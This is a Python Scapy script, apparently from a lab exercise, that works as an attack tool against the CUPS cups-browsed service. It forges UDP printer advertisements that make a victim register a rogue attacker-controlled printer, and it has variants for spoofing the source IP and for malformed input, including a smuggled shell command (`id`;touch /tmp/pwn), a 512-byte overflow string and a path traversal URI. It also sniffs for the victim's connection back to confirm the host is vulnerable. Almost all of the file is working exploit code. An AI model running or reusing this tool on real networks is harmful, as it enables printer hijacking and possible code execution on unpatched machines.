import argparse, logging, sys, time
from scapy.all import IP, UDP, TCP, Raw, send, wrpcap, AsyncSniffer, conf

log = logging.getLogger("cups_attack")
TYPE, STATE, LOC, INFO = 0x3, 3, "Lab", "Rogue advertised printer"  # ad defaults


def browse_packet(target, tport, uri, model, src=None):
    """Build one IP/UDP/Raw Browse advertisement packet."""
    payload = '%x %x %s "%s" "%s" "%s"\n' % (TYPE, STATE, uri, LOC, INFO, model)
    ip = IP(dst=target, src=src) if src else IP(dst=target)
    return ip / UDP(sport=631, dport=tport) / Raw(payload.encode())


def build_variants(a):
    """Return [(label, packet, uri)] for the chosen --variant (Task 4)."""
    uri = "ipp://%s:%d/printers/%s" % (a.adv_ip, a.adv_port, a.name)
    v = {
        # baseline: a well-formed advertisement for our virtual printer
        "baseline": lambda: browse_packet(a.target, a.target_port, uri, a.make_model),
        # spoof: forge the source IP so the ad looks like a trusted printer
        "spoof": lambda: browse_packet(a.target, a.target_port, uri, a.make_model,
                                       src=a.spoof_src or "192.168.0.123"),
        # malformed: oversized + injection/control chars + traversal URI
        "malformed": lambda: browse_packet(
            a.target, a.target_port, "ipp://%s:%d/../../etc" % (a.adv_ip, a.adv_port),
            "A" * 512 + ' `id`;touch /tmp/pwn'),
        # altport: non-standard port + https scheme
        "altport": lambda: browse_packet(
            a.target, a.target_port,
            "https://%s:%d/printers/%s" % (a.adv_ip, a.adv_port + 1, a.name), a.make_model),
    }
    labels = list(v) if a.variant == "all" else [a.variant]
    return [(name, v[name](), uri) for name in labels]


def watch_callback(adv_ports, target, iface):
    """Sniff for the victim connecting back to the advertised port = proof."""
    bpf = "tcp and src host %s and (%s)" % (
        target, " or ".join("port %d" % p for p in adv_ports))
    sniffer = AsyncSniffer(filter=bpf, iface=iface, store=True)
    sniffer.start()
    return sniffer


def main():
    p = argparse.ArgumentParser(description="Scapy CUPS discovery attack tool (lab only).")
    p.add_argument("-t", "--target", required=True, help="victim cups-browsed IP")
    p.add_argument("--target-port", type=int, default=631)
    p.add_argument("--adv-ip", required=True, help="IP the victim is told to contact")
    p.add_argument("--adv-port", type=int, default=6310)
    p.add_argument("--name", default="EvilPrinter")
    p.add_argument("--make-model", default="HP LaserJet Lab Printer", help="advertised field")
    p.add_argument("--variant", default="baseline",
                   choices=["baseline", "spoof", "malformed", "altport", "all"])
    p.add_argument("--spoof-src", help="source IP for the spoof variant")
    p.add_argument("-c", "--count", type=int, default=1, help="packets per variant")
    p.add_argument("-i", "--interval", type=float, default=1.0)
    p.add_argument("--iface")
    p.add_argument("--watch", action="store_true", help="sniff for victim callback")
    p.add_argument("--watch-timeout", type=float, default=10.0)
    p.add_argument("--dry-run", action="store_true", help="build/log but do not send")
    p.add_argument("--pcap", help="write packets to this PCAP")
    p.add_argument("--log", dest="logfile")
    p.add_argument("-v", "--verbose", action="store_true")
    a = p.parse_args()

    logging.basicConfig(
        level=logging.DEBUG if a.verbose else logging.INFO,
        format="%(asctime)s [%(levelname)s] %(message)s", datefmt="%H:%M:%S",
        handlers=[logging.StreamHandler(sys.stdout)] +
                 ([logging.FileHandler(a.logfile)] if a.logfile else []))
    conf.verb = 0

    sniffer = None
    if a.watch and not a.dry_run:
        sniffer = watch_callback([a.adv_port, a.adv_port + 1], a.target, a.iface)
        time.sleep(0.5)

    sent = []
    for label, pkt, uri in build_variants(a):
        log.info("variant=%s payload=%s", label,
                 bytes(pkt[Raw].load).decode(errors="replace").strip())
        for i in range(a.count):
            if a.dry_run:
                log.info("[dry-run] packet %d/%d (%s)", i + 1, a.count, label)
            else:
                send(pkt, iface=a.iface, verbose=0)
                log.info("sent %d/%d (%s) -> %s:%d", i + 1, a.count, label,
                         a.target, a.target_port)
            sent.append(pkt)
            time.sleep(a.interval)

    if sniffer:
        log.info("waiting %.1fs for victim callback...", a.watch_timeout)
        time.sleep(a.watch_timeout)
        hits = sniffer.stop() or []
        sent.extend(hits)
        if any(pk.haslayer(TCP) and pk[TCP].flags & 0x02 for pk in hits):
            log.warning("CALLBACK: victim contacted the advertised printer. VULNERABLE.")
        else:
            log.info("no callback observed (victim may be patched/filtered).")

    if a.pcap and sent:
        wrpcap(a.pcap, sent)
        log.info("wrote %d packet(s) to %s", len(sent), a.pcap)


if __name__ == "__main__":
    main()
